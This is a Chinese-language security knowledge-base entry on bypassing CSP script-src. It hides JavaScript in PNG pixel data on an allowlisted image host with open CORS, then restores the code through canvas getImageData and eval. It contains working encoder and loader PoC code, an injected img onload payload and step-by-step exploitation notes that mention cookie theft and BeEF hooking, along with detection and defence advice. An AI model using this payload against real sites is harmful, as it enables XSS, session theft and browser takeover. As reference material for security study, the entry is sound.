---
id: web-generic-xss-csp-bypass-png-canvas-hidden-js
title: PNG 像素隐写承载 JS + canvas getImageData 还原 eval：借 CSP 白名单图片域（ACAO *）绕过 script-src
type: scenario
domain: web
path: web/generic/xss
technique: csp-bypass-png-canvas-getimagedata-hidden-js-eval
tags:
- xss
- csp-bypass
- canvas
- png-steganography
- javascript
- cors
- allowlist
- unsafe-inline
- unsafe-eval
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1197
  verified_at: '2026-12-14T00:09:21+08:00'
  notes: 已对照原文全文与21张图片核对：putImageData按RGB写字符导出PNG、上传白名单图片域、img crossorigin=anonymous配合ACAO通配、canvas getImageData还原后eval，图片06确认CSP配置、14确认画布污染报错、15确认响应头、16确认cookie弹窗、19-21确认BeEF上线；原文未涉及产品版本，未设affected_versions
url: /docs/web/generic/xss/web-generic-xss-csp-bypass-png-canvas-hidden-js/
draft: false
kb_aliases:
- canvas CSP 绕过
- PNG 隐藏 JavaScript
- getImageData eval
- 图片隐写 XSS
- CSP 白名单图片域绕过
- Twitter 图片 XSS
- putImageData 隐写
---

## 一句话结论

把 JavaScript 源码按 `charCodeAt` 逐字符写入 canvas 像素的 RGB 通道并导出 PNG，上传到 CSP 白名单内的图片域（如 Twitter 的 pbs.twimg.com，其响应带 `Access-Control-Allow-Origin: *`）；再在注入点插入 `<img crossorigin="anonymous" id="jsimg" onload="javascript:eval(atob('<加载器>'))">`，加载器把图片画入画布、用 `getImageData` 取回隐藏字节拼成源码并 `eval` 执行——`script-src` 只拦截脚本资源，图片域被白名单放行，外部 JS 借“图片”形态绕过 CSP 主机白名单，实现 XSS。

## 原理

- **CSP 配置的薄弱点**：常见配置如 `script-src 'self' 'unsafe-inline' 'unsafe-eval'; img-src 'self' https://pbs.twimg.com`——`unsafe-inline`/`unsafe-eval` 允许内联事件与 eval（很多站点为避免误报而开启），而 `img-src` 为加载社交平台图片把整个图片域加入白名单。攻击者无法让浏览器从任意域加载脚本，但可以加载任意图片。
- **把 JS 写进像素**：`CanvasRenderingContext2D.putImageData` 可把任意 RGBA 像素数据写入画布；`charCodeAt` 把每个字符转成 0–65535 的整数，依次填入像素的 R、G、B 通道（Alpha 固定 255），一个像素承载 3 个字符；`canvas.toDataURL()` 导出 PNG。这样 JS 源码变成一张“噪声图”。
- **图片域即脚本托管**：把生成的 PNG 上传到 Twitter 等允许匿名图片托管且被目标 CSP 白名单的站点；这类图片 CDN 通常返回 `Access-Control-Allow-Origin: *`，允许跨域读取像素。
- **画布取回并执行**：注入的 `<img>` 加载该图片，`onload` 中的内联 JS 创建 canvas、`drawImage(img)` 后 `getImageData` 读取像素，跳过 Alpha 通道、用 `String.fromCharCode` 把 R/G/B 还原为字符串，`eval` 执行——即从“图片”中取回并运行任意 JavaScript。
- **crossorigin 是必要细节**：跨域图片直接绘制到画布会“污染（taint）”画布，之后 `getImageData` 抛 `SecurityError: The canvas has been tainted by cross-origin data`。给 `<img>` 加 `crossorigin="anonymous"`，配合服务端 `Access-Control-Allow-Origin: *`，画布不被污染，才能读取像素。
- **为什么算绕过**：CSP 的 `script-src` 主机白名单针对 `<script src>` 等脚本加载；本技术没有任何脚本资源请求，代码内容以图片字节形式从被允许的 `img-src` 域进入页面，再经内联事件 + eval 还原，绕过了“只允许 self 脚本”的限制。

## 触发条件

- 目标存在 HTML 注入/XSS 注入点（可插入 `<img>` 标签与事件属性）。
- CSP 允许内联事件处理器或 eval（`unsafe-inline`/`unsafe-eval`，或非严格 nonce 配置下的等价宽松项）。
- CSP 的 `img-src`（或 `default-src`）白名单包含可上传/托管任意图片的域（社交平台、图床、CDN），且该域响应带 `Access-Control-Allow-Origin: *`。
- 攻击者能向该图片域上传 PNG（注册账号即可）。
- 图片尺寸需满足平台限制（太小可能上传失败，可用随机注释把源码撑大）。

## 利用步骤

1. 准备要执行的 JS（如 `alert(document.cookie)` 或 BeEF hook.js），用 canvas 编码函数把源码写入像素并导出 PNG：
   - 每 3 个字符一组写入一个像素的 R/G/B，Alpha=255；源码后追加随机注释（Lorem ipsum 等）以增大图片尺寸。
2. 将 PNG 上传到 CSP 白名单内的图片域（如 Twitter），取得图片直链（如 `https://pbs.twimg.com/media/....png`）。
3. 构造加载器 JS：创建 canvas、`drawImage` 该图片、`getImageData` 读像素、`String.fromCharCode` 还原字符串、`eval` 执行；把加载器 base64 后放入 `onload`。
4. 在注入点插入：`<img src="<图片直链>" crossorigin="anonymous" id="jsimg" onload="javascript:eval(atob('<base64 加载器>'))">`。
5. 受害者打开页面：图片加载 → onload 执行加载器 → 从像素还原隐藏 JS → eval 执行（原文实测 `alert(document.cookie)` 弹出 csrftoken；BeEF hook.js 成功上线）。

## PoC

```javascript
// 编码：把字符串写入像素并导出 PNG
(function() {
    function encode(a) {
        if (a.length) {
            var c = a.length,
                e = Math.ceil(Math.sqrt(c / 3)),
                f = e,
                g = document.createElement("canvas"),
                h = g.getContext("2d");
            g.width = e, g.height = f;
            var j = h.getImageData(0, 0, e, f), k = j.data, l = 0;
            for (var m = 0; m < f; m++)
                for (var n = 0; n < e; n++) {
                    var o = 4 * (m * e) + 4 * n,
                        p = a[l++], q = a[l++], r = a[l++];
                    (p || q || r) && (p && (k[o] = ord(p)), q && (k[o + 1] = ord(q)), r && (k[o + 2] = ord(r)), k[o + 3] = 255)
                }
            return h.putImageData(j, 0, 0), h.canvas.toDataURL()
        }
    }
    var ord = function ord(a) { var c = a + "", e = c.charCodeAt(0); return e },
        d = document, b = d.body, img = new Image;
    var stringenc = "alert(document.cookie)/*随机注释撑大图片*/";
    img.src = encode(stringenc), b.innerHTML = "", b.appendChild(img)
})();
```

```javascript
// 加载器：从图片像素还原源码并执行（base64 后放入 onload）
t = document.getElementById("jsimg");
var s = String.fromCharCode, c = document.createElement("canvas");
var cx = c.getContext("2d"), w = t.offsetWidth, h = t.offsetHeight;
c.width = w; c.height = h;
cx.drawImage(t, 0, 0);
var x = cx.getImageData(0, 0, w, h).data, a = "";
for (var i = 0; i < x.length; i += 4) {
    if (x[i + 0]) a += s(x[i + 0]);
    if (x[i + 1]) a += s(x[i + 1]);
    if (x[i + 2]) a += s(x[i + 2]);
}
eval(a);
```

```html
<!-- 注入点 payload（示意，loader 为上面的 base64） -->
<img src="https://pbs.twimg.com/media/xxxx.png"
     crossorigin="anonymous" id="jsimg"
     onload="javascript:eval(atob('<base64 loader>'))">
```

说明：原文实测未加 `crossorigin="anonymous"` 时报 `The canvas has been tainted by cross-origin data`；补上后成功执行 `alert(document.cookie)` 并外带 csrftoken，另将 BeEF hook.js 编码成 PNG 后成功上线被控浏览器。

## 变体与关联

- 变体：托管平台可换成任何被 CSP 白名单且返回 `ACAO: *` 的图片域（图床、社交平台、对象存储）；BeEF hook.js 等完整外部库同样可编码成 PNG，等价于“任意外部 JS 加载”。
- 变体：编码方式可改为每像素 4 字符（含 Alpha）、按行读取、或先 base64/压缩再写入像素，提高容量。
- 关联：[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（白名单域上的 JSONP/gadget 绕过）；[[web-generic-xss-csp-self-uploaded-js-same-origin-script]]（同源自托管脚本绕过）；[[web-generic-xss-csp-unsafe-eval-name-externalized-staged-eval]]（依赖 unsafe-eval 的分段执行）。
- 边界：CSP 使用 nonce/hash + `strict-dynamic` 且无 `unsafe-inline`/`unsafe-eval` 时失效；图片域不在白名单、响应无 `ACAO: *`（画布污染）、或上传图片被转码/压缩破坏像素时失效。

## 检测与防御

- 检测：CSP 报告出现对图片域的异常加载并伴随内联脚本执行；页面中出现 `crossorigin="anonymous"` 且 `onload` 含 `eval`/`atob` 的 img；前端行为中出现 `getImageData` 后紧跟 `eval`；图片内容熵异常高（噪声图）且尺寸与正常业务图片不符。
- 防御：CSP 使用 nonce/hash + `strict-dynamic`，移除 `unsafe-inline`/`unsafe-eval`；不要为图片把用户可上传内容的域加入 `script-src`/`default-src`；图片域与脚本源分离并限制 `img-src`；对用户上传图片做转码/压缩（破坏像素隐写）；输出编码修复 HTML 注入根因；用 CSP Evaluator 审计策略。
